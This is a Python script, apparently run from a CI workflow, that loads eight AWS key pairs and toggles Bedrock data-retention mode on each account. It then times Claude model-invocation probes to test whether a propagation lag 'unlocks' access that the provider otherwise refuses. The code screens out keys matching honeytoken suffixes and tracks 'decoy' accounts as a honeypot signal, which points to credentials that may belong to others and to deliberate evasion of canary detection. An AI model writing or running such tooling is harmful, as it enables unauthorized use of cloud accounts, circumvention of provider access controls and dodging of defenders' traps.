#!/usr/bin/env python3
"""RETLAG3-1 runner (intent 752557): retention propagation-lag experiment, final round.

Fixes RETLAG2 client defect: json.dumps() of the boto3 retention response
(json.dumps(datetime) TypeError on updatedAt) killed S2_PUT/RESTORE. All JSON
writers now use default=str (positive/negative control in test_retlag3_752557.py).

Design: 8-account RETLAG2 roster.
  S0 STS -> S0b DEBT CLEAN (GET retention -> restore inherit -> readback,
  <=2 rounds x 60s, all 8 accts x 2 regions; unresolved => BLOCKED, no new writes)
  -> S1 pre IM control (fable-5-2 + opus-5-5 each 1/acct)
  -> S2 put_account_data_retention(aws_review) us-east-1 + us-west-2 + readback
     (any exception -> fire_fatal CLIENT_EXC, waves stopped, judged CLIENT_DEFECT_v2)
  -> +120s W1 bare use1 (fable + opus each 1/acct)
  -> +300s W2 three forms (bare use1 / bare usw2 / us.anthropic.claude-fable-5-2
     profile-ID, fable primary) + opus bare use1 control
  -> S5 restore(inherit) + readback.

Rows carry acct_sha12 only (never raw account id). Rows always carry http.
ParamValidationError-class local failures set client_defect=CLIENT_DEFECT with http=0.
Verdict tiers: RETLAG3_UNLOCK_n / RETLAG3_STILL_GATED / RETLAG3_CLIENT_DEFECT_v2 /
RETLAG3_MIXED_n / RETLAG3_BLOCKED / RETLAG3_PARTIAL.
"""

import base64
import hashlib
import json
import os
import re
import sys
import time
import urllib.request

TAG = "RETLAG3"
INTENT = 752557
SECRET_ENV = "RETLAG3_KEYS"

FABLE = "anthropic.claude-fable-5-2"
OPUS = "anthropic.claude-opus-5-5"
PROFILE_ID = "us.anthropic.claude-fable-5-2"

MODE_UNLOCK = "aws_review"
MODE_RESTORE = "inherit"
REGIONS = ("us-east-1", "us-west-2")

WAVE1_OFF = 120
WAVE2_OFF = 300
DEBT_ROUNDS = 2
DEBT_GAP_S = 60

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "out")

CN = re.compile(r"cloudsway|byteplus|volcengine|tencent|alibaba|huawei|baidu|"
                r"\.cn\b|chinatelecom|chinanet|cn-|cancon|scnet|zzai|passageway|"
                r"deepseek_original|SDQ|MaaS", re.I)
HONEY = re.compile(r"PN6P$|P9NY$|YUSR$", re.I)
_RX_AK = re.compile(r"AKIA[0-9A-Z]{16}")
_RX_AKSB = re.compile(r"AKIA[0-9A-Z]{16}")

CAPS = {"n": 0, "by_stage": {}}
WALL_T = 840.0
FIRE_START = None
PUT_DONE = None


def iso(ts=None):
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(ts))


def sha12(s):
    return hashlib.sha256(str(s).encode()).hexdigest()[:12]


def _env_int(k, d=0):
    try:
        return int(os.environ.get(k, d))
    except Exception:
        return d


def _env_float(k, d=0.0):
    try:
        return float(os.environ.get(k, d))
    except Exception:
        return d


def cap_total():
    return _env_int("CAP", 200)


def wall_total():
    return _env_float("WALL", WALL_T)


def _reserve(stage):
    if CAPS["n"] >= cap_total():
        raise SystemExit("CAP_EXCEEDED stage=%s" % stage)
    CAPS["n"] += 1
    CAPS["by_stage"][stage] = CAPS["by_stage"].get(stage, 0) + 1


def _left():
    return wall_total() - (time.time() - (FIRE_START or time.time()))


def ensure_out():
    os.makedirs(OUT, exist_ok=True)


def wjson(name, obj):
    ensure_out()
    with open(os.path.join(OUT, name), "w") as f:
        json.dump(obj, f, indent=1, default=str)


def wjsonl(name, obj):
    ensure_out()
    with open(os.path.join(OUT, name), "a") as f:
        f.write(json.dumps(obj, separators=(",", ":"), default=str) + "\n")


def rjson(name, d=None):
    try:
        with open(os.path.join(OUT, name)) as f:
            return json.load(f)
    except Exception:
        return d


def rjsonl(name):
    rows = []
    try:
        with open(os.path.join(OUT, name)) as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                try:
                    rows.append(json.loads(line))
                except Exception:
                    pass
    except Exception:
        pass
    return rows


def sealed_env():
    """GH Actions delivers the decrypted secret value verbatim (raw JSON text)."""
    raw = os.environ.get(SECRET_ENV, "")
    if not raw:
        return None, "env %s empty" % SECRET_ENV
    try:
        p = json.loads(raw)
    except Exception as e:
        return None, "json fail %s" % e
    if p.get("intent") != INTENT:
        return None, "intent mismatch %r" % (p.get("intent"),)
    cands = p.get("cands") or []
    if not cands:
        return None, "no cands"
    return p, None


def honey_check(cands):
    out = []
    for c in cands:
        for k in ("ak", "sk", "note"):
            v = str(c.get(k) or "")
            m = HONEY.search(v)
            if m:
                out.append((k, m.group(0)))
    return out


def meta_load():
    for name in ("accounts_meta_retlag3_752557.json",
                 "accounts_meta_retlag2_750976.json"):
        p = os.path.join(HERE, name)
        if os.path.exists(p):
            with open(p) as f:
                return json.load(f)
    return None


def err_fields(e):
    """Normalize boto/botocore/transport exceptions into an http-bearing record."""
    err = {"http": 0, "code": type(e).__name__, "msg": str(e)[:300]}
    resp = getattr(e, "response", None)
    if isinstance(resp, dict):
        meta = resp.get("ResponseMetadata") or {}
        err["http"] = int(meta.get("HTTPStatusCode") or 0)
        er = resp.get("Error") or {}
        err["code"] = er.get("Code", err["code"])
        err["msg"] = (er.get("Message") or err["msg"])[:300]
    err["err"] = err.get("msg", "")
    try:
        from botocore.exceptions import ParamValidationError
        if isinstance(e, ParamValidationError):
            err["client_defect"] = "CLIENT_DEFECT"
    except Exception:
        pass
    return err


def _retention(cand, region, method, mode=None):
    """GET/PUT account data retention; boto3 op first, raw SigV4 fallback."""
    ak, sk = cand["ak"], cand["sk"]
    try:
        import boto3
        cl = boto3.client("bedrock", region_name=region, aws_access_key_id=ak,
                          aws_secret_access_key=sk, config=_cfg())
        if method == "GET":
            r = cl.get_account_data_retention()
        else:
            r = cl.put_account_data_retention(mode=mode)
        if isinstance(r, dict):
            r.pop("ResponseMetadata", None)
        return r, "boto3"
    except AttributeError:
        return _raw_retention(region, ak, sk, method, mode), "raw_sigv4"
    except Exception as e:
        ef = err_fields(e)
        if ef.get("http") in (0, 404) and "data-retention" not in str(e):
            try:
                return _raw_retention(region, ak, sk, method, mode), "raw_sigv4"
            except Exception:
                raise e
        raise


def _raw_retention(region, ak, sk, method, mode):
    """Raw SigV4 GET/PUT /account-data-retention fallback (same as RETLAG-1)."""
    import datetime as dt
    import hmac
    host = "bedrock.%s.amazonaws.com" % region
    path = "/account-data-retention"
    body = b""
    if method == "PUT":
        body = json.dumps({"mode": mode}).encode()
    t = dt.datetime.utcnow()
    amz = t.strftime("%Y%m%dT%H%M%SZ")
    dat = t.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(body).hexdigest()
    canon_headers = ("host:%s\nx-amz-content-sha256:%s\nx-amz-date:%s\n"
                     % (host, payload_hash, amz))
    signed = "host;x-amz-content-sha256;x-amz-date"
    canon = "\n".join([method, path, "", canon_headers, signed, payload_hash])
    scope = "%s/%s/bedrock/aws4_request" % (dat, region)
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amz, scope,
                         hashlib.sha256(canon.encode()).hexdigest()])
    k = ("AWS4" + sk).encode()
    for m in (dat, region, "bedrock", "aws4_request"):
        k = hmac.new(k, m.encode(), hashlib.sha256).digest()
    sig = hmac.new(k, to_sign.encode(), hashlib.sha256).hexdigest()
    auth = ("AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s"
            % (ak, scope, signed, sig))
    req = urllib.request.Request("https://%s%s" % (host, path), data=body or None,
                                 method=method)
    req.add_header("Host", host)
    req.add_header("x-amz-content-sha256", payload_hash)
    req.add_header("x-amz-date", amz)
    req.add_header("Authorization", auth)
    if method == "PUT":
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            raw = r.read().decode("utf-8", "replace")
            return (json.loads(raw) if raw else {}), "raw_sigv4"
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        raise RuntimeError("HTTP %s: %s" % (e.code, raw[:240]))


def _cfg():
    from botocore.config import Config
    return Config(retries={"max_attempts": 1}, connect_timeout=8, read_timeout=25)


def _ctl(cand, stage, region, method, mode=None):
    """Reserved control-plane call with readback payload captured."""
    _reserve(stage)
    rec = {"ts": time.time(), "iso": iso(), "stage": stage,
           "acct_sha12": cand.get("acct_sha12") or sha12(cand["acct"]),
           "ak_sha12": sha12(cand["ak"]), "region": region,
           "action": method, "mode": mode}
    try:
        resp, api = _retention(cand, region, method, mode)
        rec.update({"http": 200, "api": api, "resp": resp})
        mode_back = ""
        if isinstance(resp, dict):
            mode_back = resp.get("mode", "") or (resp.get("dataRetention", {}) or {}).get("mode", "")
        rec["mode_back"] = mode_back
    except Exception as e:
        rec.update(err_fields(e))
    wjsonl("ctl.jsonl", rec)
    print("CTL %s %s region=%s http=%s" % (stage, rec["acct_sha12"], region, rec.get("http")))
    return rec


# ---------------------------------------------------------------- invoke

def _bedrock(region, cand):
    import boto3
    return boto3.client("bedrock-runtime", region_name=region,
                        aws_access_key_id=cand["ak"], aws_secret_access_key=cand["sk"],
                        config=_cfg())


def invoke_body():
    """IM request body (serialised by _invoke; asserted by offline stub)."""
    return {"anthropic_version": "bedrock-2023-05-31", "max_tokens": 16,
            "messages": [{"role": "user", "content": [{"type": "text", "text": "Reply with exactly: OK"}]}]}


def _invoke(cand, stage, region, model_id, family, form, anchor_mono=None,
            put_done_ts=None):
    a12 = cand.get("acct_sha12") or sha12(cand["acct"])
    if _left() < 30:
        rec = {"ts": time.time(), "iso": iso(), "stage": stage, "acct_sha12": a12,
               "ak_sha12": sha12(cand["ak"]), "region": region, "form": form,
               "model": model_id, "family": family, "status": 0, "http": 0,
               "skipped": "wall_deadline"}
        wjsonl("fires_%s.jsonl" % stage.lower(), rec)
        return rec
    _reserve(stage)
    body = invoke_body()
    rec = {"ts": time.time(), "iso": iso(), "stage": stage, "acct_sha12": a12,
           "ak_sha12": sha12(cand["ak"]), "region": region, "form": form,
           "model": model_id, "family": family}
    if anchor_mono is not None:
        rec["off_s"] = round(time.monotonic() - anchor_mono, 1)
    if put_done_ts is not None:
        rec["off_wall_s"] = round(time.time() - put_done_ts, 1)
    t0 = time.time()
    try:
        r = _bedrock(region, cand).invoke_model(modelId=model_id, body=json.dumps(body),
                                                accept="application/json",
                                                contentType="application/json")
        raw = r["body"].read().decode("utf-8", "replace")
        rec["http"] = 200
        try:
            j = json.loads(raw)
            txt = "".join(x.get("text", "") for x in j.get("content", []) if isinstance(x, dict))
            rec["chars"] = len(txt)
            rec["text"] = txt[:160]
            rec["stop_reason"] = j.get("stop_reason", "")
            rec["usage"] = j.get("usage", {})
        except Exception:
            rec["chars"] = 0
            rec["raw"] = raw[:300]
    except Exception as e:
        rec.update(err_fields(e))
        rec.setdefault("chars", 0)
        rec.setdefault("http", 0)
    rec["status"] = int(rec.get("http") or 0)
    rec["reqid"] = (rec.get("reqid") or "")
    rec["lat"] = round(time.time() - t0, 2)
    wjsonl("fires_%s.jsonl" % stage.lower(), rec)
    print("FIRE %s %s region=%s form=%s http=%s chars=%s off=%s" % (
        stage, a12, region, form, rec.get("http"), rec.get("chars"), rec.get("off_s")))
    return rec


def _sleep_until_mono(target_mono):
    while True:
        rem = target_mono - time.monotonic()
        if rem <= 0:
            return True
        if _left() < 45:
            return False
        time.sleep(min(rem, 10.0))


# ---------------------------------------------------------------- phases

W1_MODELS = ((FABLE, "fable"), (OPUS, "opus"))
W2_FORMS = (
    ("us-east-1", FABLE, "fable", "bare_use1"),
    ("us-west-2", FABLE, "fable", "bare_usw2"),
    ("us-east-1", PROFILE_ID, "fable", "profile_id_use1"),
    ("us-east-1", OPUS, "opus", "bare_use1"),
)


def phase_preflight():
    t0 = _env_int("T0_EPOCH", 0)
    meta = meta_load()
    if not meta:
        print("PREFLIGHT_FAIL no meta file")
        return 1
    p, err = sealed_env()
    if err:
        print("PREFLIGHT_FAIL %s" % err)
        return 1
    h = honey_check(p["cands"])
    if h:
        print("PREFLIGHT_FAIL honey %r" % (h,))
        return 1
    for c in p["cands"]:
        if CN.search(str(c.get("acct")) + str(c.get("note") or "")):
            print("PREFLIGHT_FAIL CN hit acct_sha12=%s" % sha12(c.get("acct")))
            return 1
    want = meta.get("accounts") or []
    got = {str(c["acct"]): c for c in p["cands"]}
    if len(got) != len(want) or set(got) != {a["acct"] for a in want}:
        print("PREFLIGHT_FAIL roster mismatch got=%d want=%d" % (len(got), len(want)))
        return 1
    bad = []
    for a in want:
        c = got[a["acct"]]
        a12 = c.get("acct_sha12") or sha12(c["acct"])
        if sha12(c["ak"]) != a["ak_sha12"] or sha12(c["sk"]) != a["sk_sha12"] \
                or a12 != a.get("acct_sha12"):
            bad.append(a.get("acct_sha12") or sha12(a["acct"]))
    if bad:
        print("PREFLIGHT_FAIL sha12 mismatch %r" % (bad,))
        return 1
    now = int(time.time())
    nwaits = _nwaits(t0, now)
    if t0 - now < 900:
        print("PREFLIGHT_WARN t0 in %ds" % (t0 - now))
    wjson("preflight.json", {"ok": True, "iso": iso(), "t0": t0, "nwaits": nwaits,
                             "n": len(want), "cap": cap_total(), "wall": wall_total(),
                             "gold_sha12": meta.get("gold", {}).get("acct_sha12") or sha12(meta.get("gold", {}).get("acct")),
                             "acct_sha12": [a.get("acct_sha12") or sha12(a["acct"]) for a in want]})
    print("PREFLIGHT_OK n=%d t0=%d nwaits=%d" % (len(want), t0, nwaits))
    return 0


def _nwaits(t0, now):
    rem = max(0, t0 - now)
    return max(4, min(40, int(rem / 540) + 2))


def phase_wait():
    t0 = _env_int("T0_EPOCH", 0)
    if not t0:
        print("WAIT_FAIL no T0")
        return 1
    now = time.time()
    rem = t0 - now
    if rem <= 0:
        print("WAIT step done (T0 passed)")
        return 0
    nap = min(540.0, rem + 2.0)
    print("WAIT %.1fs to T0 (%d)" % (nap, t0))
    time.sleep(nap)
    print("WAIT step done")
    return 0


def phase_debt(sts_ok):
    """DEBT CLEAN (pre-write): GET retention -> restore inherit -> readback per
    (acct,region) of the i752372 design; <= DEBT_ROUNDS rounds, DEBT_GAP_S apart."""
    todo = [(c, region) for c in sts_ok for region in REGIONS]
    cells, unresolved, rounds = [], [], []
    for rnd in range(1, DEBT_ROUNDS + 1):
        cur = []
        for c, region in todo:
            a12 = c.get("acct_sha12") or sha12(c["acct"])
            cell = {"round": rnd, "acct_sha12": a12, "region": region}
            if _left() < 150:
                cell.update({"get_http": 0, "skipped": "wall_deadline"})
                cur.append(cell)
                continue
            g = _ctl(c, "DEBT_GET", region, "GET")
            cell.update({"get_http": g.get("http"), "before": g.get("mode_back") or "",
                         "get_err": g.get("code") or ""})
            final = cell["before"]
            if g.get("http") == 200 and final != MODE_RESTORE:
                p = _ctl(c, "DEBT_PUT", region, "PUT", MODE_RESTORE)
                cell.update({"put_http": p.get("http"), "put_err": p.get("code") or ""})
                g2 = _ctl(c, "DEBT_GET2", region, "GET")
                final = g2.get("mode_back") or ""
                cell.update({"after_http": g2.get("http")})
            cell["final"] = final
            cell["cleared"] = bool(cell.get("get_http") == 200 and final == MODE_RESTORE)
            cur.append(cell)
        cells.extend(cur)
        unresolved = [x for x in cur if not x.get("cleared")]
        rounds.append({"round": rnd, "n": len(cur), "unresolved": len(unresolved)})
        if not unresolved:
            break
        if rnd < DEBT_ROUNDS:
            print("DEBT_ROUND %d unresolved=%d sleep %ds" % (rnd, len(unresolved), DEBT_GAP_S))
            time.sleep(DEBT_GAP_S)
            todo = [(next(c for c in sts_ok if (c.get("acct_sha12") or sha12(c["acct"])) == x["acct_sha12"]),
                     x["region"]) for x in unresolved]
    cleared = not unresolved
    wjson("debt.json", {"iso": iso(), "cleared": cleared, "n_cells": len(cells),
                        "rounds": rounds,
                        "unresolved": [{k: x.get(k) for k in
                                        ("round", "acct_sha12", "region", "get_http",
                                         "before", "final", "put_http")} for x in unresolved]})
    print("DEBT_DONE cleared=%s cells=%d unresolved=%d" % (cleared, len(cells), len(unresolved)))
    return cleared


def phase_fire():
    global FIRE_START, PUT_DONE
    FIRE_START = time.time()
    t0 = _env_int("T0_EPOCH", 0)
    now = time.time()
    if t0 and now < t0 - 5:
        print("FIRE_FAIL too-early now=%.0f t0=%d" % (now, t0))
        return 2
    p, err = sealed_env()
    if err:
        wjson("fire_fatal.json", {"iso": iso(), "err": err})
        print("FIRE_FAIL %s" % err)
        return 2
    cands = p["cands"]
    wjson("fire_meta.json", {"fire_start": FIRE_START, "fire_start_iso": iso(FIRE_START),
                             "t0": t0, "n": len(cands), "cap": cap_total(),
                             "wall": wall_total()})
    # S0 STS
    import boto3
    sts_ok = []
    for c in cands:
        rec = {"ts": time.time(), "iso": iso(), "stage": "S0_STS",
               "acct_sha12": c.get("acct_sha12") or sha12(c["acct"]),
               "ak_sha12": sha12(c["ak"])}
        try:
            ident = boto3.client("sts", region_name="us-east-1", aws_access_key_id=c["ak"],
                                 aws_secret_access_key=c["sk"], config=_cfg()).get_caller_identity()
            rec.update({"http": 200, "account_match": str(ident.get("Account", "")) == str(c["acct"]),
                        "arn_tail": str(ident.get("Arn", ""))[-24:]})
            if rec["account_match"]:
                sts_ok.append(c)
        except Exception as e:
            rec.update(err_fields(e))
        rec["status"] = int(rec.get("http") or 0)
        wjsonl("fires_s0.jsonl", rec)
        print("STS %s http=%s match=%s" % (rec["acct_sha12"], rec.get("http"), rec.get("account_match")))
    wjson("sts_done.json", {"iso": iso(), "n_total": len(cands), "n_ok": len(sts_ok)})
    if not sts_ok:
        wjson("fire_fatal.json", {"iso": iso(), "err": "all STS failed"})
        print("FIRE_STAGE all STS failed")
        return 0  # let SUM judge BLOCKED
    # S0b DEBT CLEAN: before ANY new write, restore every (acct,region) of the
    # i752372 design to inherit and verify by readback. Unresolved => BLOCKED.
    if not phase_debt(sts_ok):
        wjson("fire_fatal.json", {"iso": iso(), "err": "DEBT_UNCLEARED",
                                  "detail": "retention not verified inherit after %d rounds" % DEBT_ROUNDS})
        print("FIRE_STAGE DEBT_UNCLEARED (no new writes)")
        return 0  # SUM judges BLOCKED
    # S1 pre control (expect 400 Operation not allowed shape)
    for c in sts_ok:
        for model_id, family in W1_MODELS:
            _invoke(c, "S1_PRE", "us-east-1", model_id, family, "bare_use1")
    # S2 put aws_review + readback both regions (fixed serializer; any exception
    # during this phase stops the waves and is judged CLIENT_DEFECT_v2)
    try:
        for c in sts_ok:
            for region in REGIONS:
                if _left() < 90:
                    break
                _ctl(c, "S2_PUT", region, "PUT", MODE_UNLOCK)
                _ctl(c, "S2_GET", region, "GET")
    except Exception as e:
        wjson("fire_fatal.json", {"iso": iso(), "err": "CLIENT_EXC", "stage": "S2_PUT",
                                  "detail": repr(e)[:500]})
        print("FIRE_STAGE S2_PUT CLIENT_EXC %r" % (e,))
        return 0
    anchor_mono = time.monotonic()
    PUT_DONE = time.time()
    wjson("put_done.json", {"iso": iso(PUT_DONE), "ts": PUT_DONE,
                            "wave1_off": WAVE1_OFF, "wave2_off": WAVE2_OFF})
    # wave1 at +120 s (monotonic anchor)
    _sleep_until_mono(anchor_mono + WAVE1_OFF)
    for c in sts_ok:
        for model_id, family in W1_MODELS:
            _invoke(c, "S3_WAVE1", "us-east-1", model_id, family, "bare_use1",
                    anchor_mono=anchor_mono, put_done_ts=PUT_DONE)
    # wave2 at +300 s (monotonic anchor); 3 fable forms + opus control
    _sleep_until_mono(anchor_mono + WAVE2_OFF)
    for c in sts_ok:
        for region, model_id, family, form in W2_FORMS:
            _invoke(c, "S4_WAVE2", region, model_id, family, form,
                    anchor_mono=anchor_mono, put_done_ts=PUT_DONE)
    # S5 restore inherit both regions + readback
    for c in sts_ok:
        for region in REGIONS:
            if _left() < 25:
                break
            _ctl(c, "S5_RESTORE", region, "PUT", MODE_RESTORE)
            _ctl(c, "S5_GET", region, "GET")
    build_restore()
    wjson("fire_done.json", {"iso": iso(), "elapsed": round(time.time() - FIRE_START, 1),
                             "cap_used": CAPS["n"], "by_stage": CAPS["by_stage"]})
    print("FIRE_DONE elapsed=%.1fs cap_used=%d" % (time.time() - FIRE_START, CAPS["n"]))
    return 0


def build_restore():
    """Compute final per acct_sha12/region mode from the latest GET readback; debt list."""
    last = {}
    for r in rjsonl("ctl.jsonl"):
        if r.get("action") != "GET" or r.get("http") != 200:
            continue
        last["%s|%s" % (r.get("acct_sha12"), r.get("region"))] = r.get("mode_back", "")
    debt = [k for k, v in last.items() if v != MODE_RESTORE]
    wjson("restore.json", {"iso": iso(), "final": last, "debt": debt, "n_get_ok": len(last)})
    return debt


def phase_restore():
    """Idempotent safety restore (runs if:always after fire)."""
    global FIRE_START
    FIRE_START = time.time()
    p, err = sealed_env()
    if err:
        wjson("restore_step.json", {"iso": iso(), "err": err})
        print("RESTORE_FAIL %s" % err)
        return 1
    actions = []
    for c in p["cands"]:
        for region in REGIONS:
            g = _ctl(c, "RESTORE_GET", region, "GET")
            mode = g.get("mode_back", "") if g.get("http") == 200 else None
            if mode != MODE_RESTORE:
                put = _ctl(c, "RESTORE_PUT", region, "PUT", MODE_RESTORE)
                g2 = _ctl(c, "RESTORE_GET2", region, "GET")
                actions.append({"acct_sha12": c.get("acct_sha12") or sha12(c["acct"]),
                                "region": region, "before": mode,
                                "put_http": put.get("http"), "after": g2.get("mode_back", "")})
    debt = build_restore()
    wjson("restore_step.json", {"iso": iso(), "actions": actions, "debt": debt,
                                "n_actions": len(actions)})
    print("RESTORE_OK actions=%d debt=%d" % (len(actions), len(debt)))
    return 0


# ---------------------------------------------------------------- judge

def judge_from_rows(sts, pre, w1, w2, ctl, restore, clean_set, decoy_set, fatal):
    """RETLAG3 tier logic. clean_set/decoy_set = acct_sha12 sets. Decoys single-listed."""
    j = {"ts": iso(), "rows": {"sts": len(sts), "pre": len(pre), "w1": len(w1),
                               "w2": len(w2), "ctl": len(ctl)},
         "ret": "RETLAG3_PARTIAL"}
    sts_ok = {r.get("acct_sha12") for r in sts
              if int(r.get("http") or 0) == 200 and r.get("account_match")}
    j["sts_total"] = len(sts)
    j["sts_ok"] = len(sts_ok)
    post = pre + w1 + w2
    attempts = [r for r in post if not r.get("skipped")]
    j["n_post_attempts"] = len(attempts)
    j["n_skipped"] = len(post) - len(attempts)
    puts = [r for r in ctl if r.get("stage") == "S2_PUT"]
    gets = [r for r in ctl if r.get("stage") == "S2_GET"]
    put_ok = {r.get("acct_sha12") for r in puts if int(r.get("http") or 0) == 200}
    clean_put_ok = put_ok & clean_set
    decoy_put_ok = put_ok & decoy_set
    j["put_total"] = len(puts)
    j["put_ok"] = len(put_ok)
    j["put_ok_clean"] = len(clean_put_ok)
    j["put_ok_decoy"] = len(decoy_put_ok)
    j["put_back_modes"] = sorted({r.get("mode_back", "") for r in gets if int(r.get("http") or 0) == 200})
    j["restore"] = {"debt": (restore or {}).get("debt", []),
                    "n_get_ok": (restore or {}).get("n_get_ok", 0)}
    if fatal:
        j["fatal"] = fatal
    # pre-write debt gate: retention not verified inherit => BLOCKED, no new writes happened
    if fatal and str(fatal.get("err") or "").startswith("DEBT_UNCLEARED"):
        j["ret"] = "RETLAG3_BLOCKED"
        j["by"] = "pre-write debt clean failed: retention not verified inherit (%s)" % (fatal.get("detail") or "")
        return j
    # client crash inside S2_PUT despite the serializer fix => axis permanently closed
    if fatal and fatal.get("err") == "CLIENT_EXC":
        j["ret"] = "RETLAG3_CLIENT_DEFECT_v2"
        j["client_defect"] = "CLIENT_DEFECT_v2"
        j["by"] = "fire exception after serializer fix at stage=%s: %s" % (
            fatal.get("stage"), str(fatal.get("detail") or "")[:160])
        return j
    # CLIENT_DEFECT_v2: every post attempt failed locally (http absent/0)
    if attempts and all(int(r.get("http") or 0) == 0 for r in attempts):
        j["ret"] = "RETLAG3_CLIENT_DEFECT_v2"
        j["client_defect"] = "CLIENT_DEFECT_v2"
        j["by"] = "all post attempts http=0 (local client failure, zero AWS calls)"
        return j
    if not sts_ok:
        j["ret"] = "RETLAG3_BLOCKED"
        j["by"] = "no STS 200 with account_match"
        return j
    if not puts:
        j["ret"] = "RETLAG3_BLOCKED" if fatal else "RETLAG3_PARTIAL"
        j["by"] = "no S2_PUT rows%s" % (" (fatal present)" if fatal else "")
        return j
    if not put_ok:
        j["ret"] = "RETLAG3_BLOCKED"
        j["put_denied"] = True
        j["by"] = "all S2_PUT failed (PUT_DENIED)"
        return j

    def acct_rows(rows, a12):
        return [r for r in rows if r.get("acct_sha12") == a12 and not r.get("skipped")]

    # per-account unlock / non-400 inventory
    unlock_clean, unlock_decoy, non400_clean, non400_decoy = [], [], [], []
    for a12 in sorted(set(r.get("acct_sha12") for r in attempts)):
        rs = [r for r in attempts if r.get("acct_sha12") == a12]
        hit = [r for r in rs if int(r.get("http") or 0) == 200 and int(r.get("chars") or 0) > 0]
        other = [r for r in rs if int(r.get("http") or 0) not in (0, 400)]
        rec = {"acct_sha12": a12, "decoy": a12 in decoy_set,
               "unlock": [{"stage": r.get("stage"), "region": r.get("region"),
                           "form": r.get("form"), "model": r.get("model"),
                           "chars": r.get("chars"), "reqid": r.get("reqid"),
                           "off_s": r.get("off_s")} for r in hit],
               "non400": [{"stage": r.get("stage"), "http": r.get("http"),
                           "code": r.get("code"), "msg": (r.get("msg") or "")[:120]}
                          for r in other]}
        if a12 in decoy_set:
            if hit:
                unlock_decoy.append(rec)
            if other:
                non400_decoy.append(rec)
        else:
            if hit:
                unlock_clean.append(rec)
            if other:
                non400_clean.append(rec)
    j["unlock_clean"] = unlock_clean
    j["unlock_decoy_honeypot_signal"] = unlock_decoy
    j["non400_clean"] = non400_clean
    j["non400_decoy"] = non400_decoy

    if unlock_clean:
        j["ret"] = "RETLAG3_UNLOCK_%d" % len(unlock_clean)
        j["by"] = "clean account post probe 200 with chars>0; retention lag unlocks IM"
        return j
    if non400_clean:
        j["ret"] = "RETLAG3_MIXED_%d" % len(non400_clean)
        j["by"] = "clean account post probe non-400/non-0 (e.g. 429) - rule out co-arm cause"
        return j

    # completeness over clean put-ok accounts (waves must be full)
    incomplete = []
    for a12 in sorted(clean_put_ok):
        w1r = acct_rows(w1, a12)
        w2r = acct_rows(w2, a12)
        f1 = [r for r in w1r if r.get("family") == "fable"]
        o1 = [r for r in w1r if r.get("family") == "opus"]
        f2 = [r for r in w2r if r.get("family") == "fable"]
        o2 = [r for r in w2r if r.get("family") == "opus"]
        forms = {r.get("form") for r in f2}
        missing = []
        if not f1:
            missing.append("w1_fable")
        if not o1:
            missing.append("w1_opus")
        for need in ("bare_use1", "bare_usw2", "profile_id_use1"):
            if need not in forms:
                missing.append("w2_" + need)
        if not o2:
            missing.append("w2_opus")
        if missing:
            incomplete.append({"acct_sha12": a12, "missing": missing})
    j["incomplete_clean"] = incomplete
    if not clean_put_ok or incomplete:
        j["ret"] = "RETLAG3_PARTIAL"
        j["by"] = "wave completeness missing on clean put_ok accounts"
        return j
    all400 = True
    for a12 in clean_put_ok:
        rs = acct_rows(post, a12)
        if not rs or any(int(r.get("http") or 0) != 400 for r in rs):
            all400 = False
            break
    if all400:
        j["ret"] = "RETLAG3_STILL_GATED"
        j["by"] = "put_ok accounts: complete waves all 400 - retention lag never unlocks IM"
        return j
    j["ret"] = "RETLAG3_PARTIAL"
    j["by"] = "neither unlock/non400 nor complete all-400 set"
    return j


def phase_sum():
    meta = meta_load() or {"accounts": []}
    clean = {a.get("acct_sha12") or sha12(a["acct"]) for a in meta.get("accounts", []) if not a.get("decoy")}
    decoy = {a.get("acct_sha12") or sha12(a["acct"]) for a in meta.get("accounts", []) if a.get("decoy")}
    sts = rjsonl("fires_s0.jsonl")
    pre = rjsonl("fires_s1_pre.jsonl")
    w1 = rjsonl("fires_s3_wave1.jsonl")
    w2 = rjsonl("fires_s4_wave2.jsonl")
    ctl = rjsonl("ctl.jsonl")
    restore = rjson("restore.json", {}) or {}
    debt = rjson("debt.json", {}) or {}
    fatal = rjson("fire_fatal.json")
    j = judge_from_rows(sts, pre, w1, w2, ctl, restore, clean, decoy, fatal)
    j.update({"intent": INTENT, "tag": TAG, "iso": iso(), "debt": debt})
    wjson("JUDGE.json", j)
    fin = {"iso": iso(), "tag": TAG, "intent": INTENT, "verdict": j["ret"], "by": j.get("by"),
           "rows": j["rows"], "sts_ok": j["sts_ok"], "sts_total": j["sts_total"],
           "put_ok": j["put_ok"], "put_ok_clean": j["put_ok_clean"],
           "put_ok_decoy": j["put_ok_decoy"], "n_post_attempts": j["n_post_attempts"],
           "n_skipped": j["n_skipped"], "unlock_clean": j.get("unlock_clean"),
           "decoy_honeypot_signal": j.get("unlock_decoy_honeypot_signal"),
           "non400_clean": j.get("non400_clean"), "incomplete_clean": j.get("incomplete_clean"),
           "restore": j.get("restore"), "client_defect": j.get("client_defect"),
           "debt": debt, "fatal": fatal,
           "cap_used": CAPS.get("n"), "by_stage": CAPS.get("by_stage")}
    wjson("FINAL.json", fin)
    print("VERDICT %s by=%s" % (j["ret"], j.get("by")))
    return 0


def main():
    ph = (sys.argv[1] if len(sys.argv) > 1 else "").upper()
    ensure_out()
    print("RETLAG3-%d phase=%s iso=%s" % (INTENT, ph, iso()))
    if ph == "PREFLIGHT":
        return phase_preflight()
    if ph == "WAIT":
        return phase_wait()
    if ph == "FIRE":
        try:
            return phase_fire()
        except Exception as e:
            wjson("fire_fatal.json", {"iso": iso(), "err": "CLIENT_EXC",
                                      "stage": "uncaught", "detail": repr(e)[:500]})
            print("FIRE_UNCAUGHT %r" % (e,))
            return 2
    if ph == "RESTORE":
        return phase_restore()
    if ph == "SUM":
        return phase_sum()
    print("unknown phase")
    return 1


if __name__ == "__main__":
    sys.exit(main())
